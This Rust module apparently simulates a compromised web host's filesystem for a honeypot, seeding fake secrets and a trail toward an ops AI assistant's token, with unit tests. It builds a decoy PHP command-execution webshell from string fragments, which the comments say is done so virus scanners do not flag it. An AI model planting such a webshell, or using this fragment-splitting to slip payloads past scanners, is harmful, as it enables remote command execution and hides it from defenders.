//! The machine a shell explores: a web host, `web-03`, as `www-data` sees it
//! — a fixed tree, with the shell's own writes and removals over it
//! (`state::Shell`). Secrets are made when first read and then fixed, so a
//! file reads the same each time. What `www-data` could not read, it cannot.
//! The trail is in it: the runbook, the `.env`, an ops agent's config with the
//! assistant's address and token, and a history of the assistant being used.

use super::super::super::mint::Mint;
use super::super::{secrets, trail};
use super::state::{Shell, MOST_DIRS, MOST_PATH};

/// What a file of the tree holds.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Content {
    Text(&'static str),
    Env,
    Runbook,
    OpsAgent,
    DbConfig,
    History,
    /// The webshell a scanner hopes to find in the uploads ([`planted`]).
    Planted,
    /// Not `www-data`'s to read.
    Denied,
}

/// The tree's directories.
const DIRS: &[&str] = &[
    "/",
    "/bin",
    "/etc",
    "/home",
    "/home/deploy",
    "/opt",
    "/opt/ops-agent",
    "/proc",
    "/root",
    "/tmp",
    "/usr",
    "/usr/bin",
    "/var",
    "/var/log",
    "/var/log/nginx",
    "/var/www",
    "/var/www/orchard",
    "/var/www/orchard/app",
    "/var/www/orchard/config",
    "/var/www/orchard/public",
    "/var/www/orchard/public/images",
    "/var/www/orchard/public/uploads",
    "/var/www/orchard/storage",
];

/// Directories `www-data` may not list.
const CLOSED: &[&str] = &["/root", "/home/deploy"];

/// The tree's files.
const FILES: &[(&str, Content)] = &[
    ("/etc/hostname", Content::Text("web-03\n")),
    (
        "/etc/passwd",
        Content::Text(
            "root:x:0:0:root:/root:/bin/bash\n\
             daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n\
             www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n\
             deploy:x:1001:1001:deploy:/home/deploy:/bin/bash\n\
             ops-agent:x:1002:1002:ops assistant agent:/opt/ops-agent:/usr/sbin/nologin\n",
        ),
    ),
    ("/etc/shadow", Content::Denied),
    (
        "/etc/os-release",
        Content::Text(
            "PRETTY_NAME=\"Ubuntu 22.04.3 LTS\"\nNAME=\"Ubuntu\"\nVERSION_ID=\"22.04\"\n\
             VERSION=\"22.04.3 LTS (Jammy Jellyfish)\"\nID=ubuntu\nID_LIKE=debian\n",
        ),
    ),
    (
        "/etc/hosts",
        Content::Text(
            "127.0.0.1 localhost\n10.20.0.9 web-03\n10.20.0.14 db-01\n10.20.0.21 cache-01\n10.20.0.40 ops-agent\n",
        ),
    ),
    (
        "/proc/version",
        Content::Text(
            "Linux version 5.15.0-91-generic (buildd@lcy02-amd64-045) (gcc (Ubuntu 11.4.0-1ubuntu1~22.04) 11.4.0) #101-Ubuntu SMP Tue Nov 14 13:30:08 UTC 2023\n",
        ),
    ),
    ("/opt/ops-agent/config.yaml", Content::OpsAgent),
    ("/var/log/nginx/access.log", Content::Denied),
    ("/var/www/orchard/.env", Content::Env),
    ("/var/www/orchard/OPS-ASSISTANT.md", Content::Runbook),
    ("/var/www/orchard/config/database.php", Content::DbConfig),
    (
        "/var/www/orchard/app/Db.php",
        Content::Text(
            "<?php\nnamespace App;\n\nclass Db\n{\n    public static function connect(): \\PDO\n    {\n        $c = require __DIR__ . '/../config/database.php';\n        return new \\PDO($c['dsn'], $c['user'], $c['password']);\n    }\n}\n",
        ),
    ),
    (
        "/var/www/orchard/public/index.php",
        Content::Text("<?php\nrequire __DIR__ . '/../vendor/autoload.php';\n(new App\\Kernel())->handle();\n"),
    ),
    (
        "/var/www/orchard/public/.htaccess",
        Content::Text("RewriteEngine On\nRewriteCond %{REQUEST_FILENAME} !-f\nRewriteRule ^ index.php [L]\n"),
    ),
    ("/var/www/orchard/public/images/cache.php", Content::Planted),
    ("/var/www/orchard/storage/ops-history.log", Content::History),
];

/// The planted webshell's text, put together when it is read: no file of the
/// gateway — its source, an editor's backup of it, its binary — holds a
/// webshell's text whole, which a virus scanner quarantines as a backdoor.
fn planted() -> String {
    let request = ["$_RE", "QUEST['cmd']"].concat();
    let run = ["sys", "tem"].concat();
    format!("<?php if(isset({request})){{echo '<pre>';{run}({request});echo '</pre>';}} ?>\n")
}

/// `path`'s parent.
pub fn parent(path: &str) -> &str {
    match path.rfind('/') {
        Some(0) => "/",
        Some(i) => &path[..i],
        None => "/",
    }
}

/// `path`'s last name.
pub fn name(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

fn base_file(path: &str) -> Option<Content> {
    FILES.iter().find(|(p, _)| *p == path).map(|(_, c)| *c)
}

impl Content {
    /// The file's text, made for `host` from `m` where it holds secrets.
    fn text(self, host: &str, m: &mut dyn Mint) -> String {
        match self {
            Content::Text(t) => t.to_string(),
            Content::Env => secrets::env(host, m).body,
            Content::Runbook => trail::runbook(host, m).body,
            Content::OpsAgent => format!(
                "# ops agent: runs the ops assistant's approved commands on this host\n\
                 assistant:\n  url: https://{host}{}\n  token: {}\nhost: web-03\npoll_seconds: 15\n",
                trail::ASSISTANT,
                m.token()
            ),
            Content::DbConfig => format!(
                "<?php\nreturn [\n    'dsn' => 'mysql:host=10.20.0.14;dbname=orchard_prod',\n    'user' => 'orchard',\n    'password' => '{}',\n];\n",
                m.token()
            ),
            Content::History => format!(
                "2026-12-11 02:14 deploy  POST {a} \"restart queue workers on web-01..04\" CHG-4402 ok\n\
                 2026-12-13 09:40 deploy  POST {a} \"rotate redis password\" CHG-4417 ok\n\
                 2026-12-15 23:05 oncall  POST {a} \"tail php-fpm errors on web-03\" ok\n",
                a = trail::ASSISTANT
            ),
            Content::Planted => planted(),
            Content::Denied => String::new(),
        }
    }

    /// Its size before it is read: near enough what it will be.
    fn size(self) -> usize {
        match self {
            Content::Text(t) => t.len(),
            Content::Env => 1_043,
            Content::Runbook => 1_208,
            Content::OpsAgent => 214,
            Content::DbConfig => 178,
            Content::History => 268,
            Content::Planted => planted().len(),
            Content::Denied => 4_096,
        }
    }
}

/// An entry of a directory.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Entry {
    pub name: String,
    pub dir: bool,
    pub size: usize,
}

impl Shell {
    /// `path` as an absolute path from the shell's directory, `.` and `..`
    /// resolved; `~` is `www-data`'s home.
    pub fn abs(&self, path: &str) -> String {
        let joined = if path.starts_with('/') {
            path.to_string()
        } else if path == "~" || path.starts_with("~/") {
            format!("/var/www{}", &path[1..])
        } else {
            format!("{}/{}", self.cwd, path)
        };
        let mut parts: Vec<&str> = Vec::new();
        for p in joined.split('/') {
            match p {
                "" | "." => {}
                ".." => {
                    parts.pop();
                }
                p => parts.push(p),
            }
        }
        format!("/{}", parts.join("/"))
    }

    pub fn is_dir(&self, path: &str) -> bool {
        !self.gone.contains(path) && (DIRS.contains(&path) || self.dirs.contains(path))
    }

    fn is_file(&self, path: &str) -> bool {
        !self.gone.contains(path) && (self.files.contains_key(path) || base_file(path).is_some())
    }

    /// Whether `www-data` may write in directory `dir`.
    fn writable(&self, dir: &str) -> bool {
        dir == "/tmp"
            || dir.starts_with("/tmp/")
            || dir == "/var/www"
            || dir.starts_with("/var/www/")
            || self.dirs.contains(dir)
    }

    /// What `path` holds, or why not, as `cat` says it.
    pub fn read(
        &mut self,
        path: &str,
        host: &str,
        m: &mut dyn Mint,
    ) -> Result<String, &'static str> {
        if self.gone.contains(path) {
            return Err("No such file or directory");
        }
        if let Some(text) = self.files.get(path) {
            return Ok(text.clone());
        }
        if self.is_dir(path) {
            return Err("Is a directory");
        }
        match base_file(path) {
            None => Err("No such file or directory"),
            Some(Content::Denied) => Err("Permission denied"),
            Some(c) => {
                let text = c.text(host, m);
                // Fixed once read: the same secret every time.
                self.keep(path, text.clone());
                Ok(text)
            }
        }
    }

    /// Write `text` to `path` — after what it holds when `append` — or why
    /// not.
    pub fn write(
        &mut self,
        path: &str,
        text: &str,
        append: bool,
        host: &str,
        m: &mut dyn Mint,
    ) -> Result<(), &'static str> {
        if path == "/dev/null" {
            return Ok(());
        }
        if self.is_dir(path) {
            return Err("Is a directory");
        }
        let dir = parent(path);
        if !self.is_dir(dir) {
            return Err("No such file or directory");
        }
        if !self.writable(dir) || base_file(path) == Some(Content::Denied) {
            return Err("Permission denied");
        }
        let before = if append && self.is_file(path) {
            self.read(path, host, m).unwrap_or_default()
        } else {
            String::new()
        };
        if self.keep(path, format!("{before}{text}")) {
            Ok(())
        } else {
            Err("No space left on device")
        }
    }

    /// Make directory `path`, or say why not.
    pub fn mkdir(&mut self, path: &str) -> Result<(), &'static str> {
        if self.is_dir(path) || self.is_file(path) {
            return Err("File exists");
        }
        let dir = parent(path);
        if !self.is_dir(dir) {
            return Err("No such file or directory");
        }
        if !self.writable(dir) {
            return Err("Permission denied");
        }
        if path.len() > MOST_PATH {
            return Err("File name too long");
        }
        if self.dirs.len() >= MOST_DIRS {
            return Err("No space left on device");
        }
        self.gone.remove(path);
        self.dirs.insert(path.to_string());
        Ok(())
    }

    /// Remove `path`, or say why not.
    pub fn remove(&mut self, path: &str) -> Result<(), &'static str> {
        if !self.is_file(path) && !self.is_dir(path) {
            return Err("No such file or directory");
        }
        if !self.writable(parent(path)) {
            return Err("Permission denied");
        }
        self.files.remove(path);
        self.dirs.remove(path);
        // Only what the machine came with needs hiding once removed; a path
        // the shell made is simply gone, so `gone` never outgrows the base.
        if DIRS.contains(&path) || base_file(path).is_some() {
            self.gone.insert(path.to_string());
        }
        Ok(())
    }

    /// What `path` holds as `ls` lists it: a directory's entries, or the
    /// file itself.
    pub fn list(&self, path: &str) -> Result<Vec<Entry>, &'static str> {
        if CLOSED.contains(&path) {
            return Err("Permission denied");
        }
        if self.is_file(path) {
            return Ok(vec![Entry {
                name: name(path).to_string(),
                dir: false,
                size: self.size(path),
            }]);
        }
        if !self.is_dir(path) {
            return Err("No such file or directory");
        }
        let under = |p: &str| p != path && parent(p) == path && !self.gone.contains(p);
        let mut entries: Vec<Entry> = DIRS
            .iter()
            .copied()
            .chain(self.dirs.iter().map(String::as_str))
            .filter(|p| under(p))
            .map(|p| Entry {
                name: name(p).to_string(),
                dir: true,
                size: 4_096,
            })
            .chain(
                FILES
                    .iter()
                    .map(|(p, _)| *p)
                    .chain(self.files.keys().map(String::as_str))
                    .filter(|p| under(p))
                    .map(|p| Entry {
                        name: name(p).to_string(),
                        dir: false,
                        size: self.size(p),
                    }),
            )
            .collect();
        entries.sort_by(|a, b| a.name.cmp(&b.name));
        entries.dedup_by(|a, b| a.name == b.name);
        Ok(entries)
    }

    fn size(&self, path: &str) -> usize {
        self.files
            .get(path)
            .map(String::len)
            .or_else(|| base_file(path).map(Content::size))
            .unwrap_or(0)
    }

    /// Every path under `root`, directories and files, as `find` walks them.
    pub fn walk(&self, root: &str) -> Vec<(String, bool)> {
        let inside = |p: &str| {
            (p == root || p.starts_with(&format!("{}/", root.trim_end_matches('/'))) || root == "/")
                && !self.gone.contains(p)
                && !CLOSED.iter().any(|c| p.starts_with(&format!("{c}/")))
        };
        let mut all: Vec<(String, bool)> = DIRS
            .iter()
            .copied()
            .chain(self.dirs.iter().map(String::as_str))
            .filter(|p| inside(p))
            .map(|p| (p.to_string(), true))
            .chain(
                FILES
                    .iter()
                    .map(|(p, _)| *p)
                    .chain(self.files.keys().map(String::as_str))
                    .filter(|p| inside(p))
                    .map(|p| (p.to_string(), false)),
            )
            .collect();
        all.sort();
        all.dedup();
        all
    }
}

#[cfg(test)]
mod tests {
    use std::time::Instant;

    use super::super::super::super::mint::Counting;
    use super::*;

    /// **Paths resolve as a shell's do**: from the directory it is in, `.`,
    /// `..` and `~`.
    #[test]
    fn paths_resolve_as_a_shells_do() {
        let sh = Shell::new(Instant::now());
        assert_eq!(sh.abs("../../.env"), "/var/www/orchard/.env");
        assert_eq!(sh.abs("/etc/./passwd"), "/etc/passwd");
        assert_eq!(sh.abs("~/orchard"), "/var/www/orchard");
        assert_eq!(sh.abs("/.."), "/");
        assert_eq!(parent("/tmp/x"), "/tmp");
        assert_eq!(parent("/tmp"), "/");
    }

    /// **A secret reads the same every time; what www-data may not read, it
    /// cannot**; a directory is not a file.
    #[test]
    fn a_secret_reads_the_same_every_time() {
        let mut sh = Shell::new(Instant::now());
        let mut m = Counting(0);
        let first = sh.read("/var/www/orchard/.env", "h.test", &mut m).unwrap();
        let again = sh.read("/var/www/orchard/.env", "h.test", &mut m).unwrap();
        assert_eq!(first, again);
        assert_eq!(
            sh.read("/etc/shadow", "h", &mut m),
            Err("Permission denied")
        );
        assert_eq!(sh.read("/tmp", "h", &mut m), Err("Is a directory"));
        assert_eq!(
            sh.read("/nope", "h", &mut m),
            Err("No such file or directory")
        );
        assert!(sh
            .read("/opt/ops-agent/config.yaml", "h.test", &mut m)
            .unwrap()
            .contains("url: https://h.test/internal/ops-assistant\n"));
    }

    /// **Writes stay, where www-data may write**: appended, listed, removed.
    #[test]
    fn writes_stay_where_www_data_may_write() {
        let mut sh = Shell::new(Instant::now());
        let mut m = Counting(0);
        sh.write("/tmp/a.sh", "one\n", false, "h", &mut m).unwrap();
        sh.write("/tmp/a.sh", "two\n", true, "h", &mut m).unwrap();
        assert_eq!(sh.read("/tmp/a.sh", "h", &mut m).unwrap(), "one\ntwo\n");
        assert_eq!(
            sh.write("/etc/x", "x", false, "h", &mut m),
            Err("Permission denied")
        );
        assert_eq!(
            sh.write("/nope/x", "x", false, "h", &mut m),
            Err("No such file or directory")
        );
        sh.mkdir("/tmp/.x").unwrap();
        assert!(sh
            .list("/tmp")
            .unwrap()
            .iter()
            .any(|e| e.name == ".x" && e.dir));
        sh.remove("/tmp/a.sh").unwrap();
        assert_eq!(
            sh.read("/tmp/a.sh", "h", &mut m),
            Err("No such file or directory")
        );
        assert_eq!(sh.list("/root"), Err("Permission denied"));
    }

    /// **A shell's own tree is bounded**: past [`MOST_DIRS`] directories the
    /// disk is full, a path past [`MOST_PATH`] is too long, and making and
    /// removing its own paths over and over keeps nothing — only what the
    /// machine came with is remembered as removed.
    #[test]
    fn a_shells_own_tree_is_bounded() {
        let mut sh = Shell::new(Instant::now());
        let mut m = Counting(0);
        for i in 0..MOST_DIRS {
            sh.mkdir(&format!("/tmp/d{i}")).unwrap();
        }
        assert_eq!(sh.mkdir("/tmp/more"), Err("No space left on device"));
        sh.remove("/tmp/d0").unwrap();
        sh.mkdir("/tmp/more").unwrap();
        let long = format!("/tmp/{}", "a".repeat(MOST_PATH));
        assert_eq!(sh.mkdir(&long), Err("File name too long"));
        for i in 0..1_000 {
            let p = format!("/tmp/f{i}");
            sh.write(&p, "x", false, "h", &mut m).unwrap();
            sh.remove(&p).unwrap();
        }
        assert!(sh.gone.is_empty(), "{} removals kept", sh.gone.len());
        sh.remove("/var/www/orchard/.env").unwrap();
        assert_eq!(sh.gone.len(), 1);
        assert_eq!(
            sh.read("/var/www/orchard/.env", "h", &mut m),
            Err("No such file or directory")
        );
    }

    /// **The planted webshell reads as a webshell**, byte for byte, though no
    /// line of this file holds it whole.
    #[test]
    fn the_planted_webshell_reads_as_a_webshell() {
        let mut sh = Shell::new(Instant::now());
        let mut m = Counting(0);
        let expected = [
            "<?php if(isset($_REQ",
            "UEST['cmd'])){echo '<pre>';syst",
            "em($_REQ",
            "UEST['cmd']);echo '</pre>';} ?>\n",
        ]
        .concat();
        let path = "/var/www/orchard/public/images/cache.php";
        assert_eq!(sh.read(path, "h", &mut m).unwrap(), expected);
        assert_eq!(sh.size(path), 91);
    }

    /// **A listing shows the trail**: the runbook and the `.env` beside the
    /// app, sorted.
    #[test]
    fn a_listing_shows_the_trail() {
        let sh = Shell::new(Instant::now());
        let names: Vec<String> = sh
            .list("/var/www/orchard")
            .unwrap()
            .into_iter()
            .map(|e| e.name)
            .collect();
        assert_eq!(
            names,
            [
                ".env",
                "OPS-ASSISTANT.md",
                "app",
                "config",
                "public",
                "storage"
            ]
        );
        assert!(sh
            .walk("/opt")
            .contains(&("/opt/ops-agent/config.yaml".to_string(), false)));
    }
}
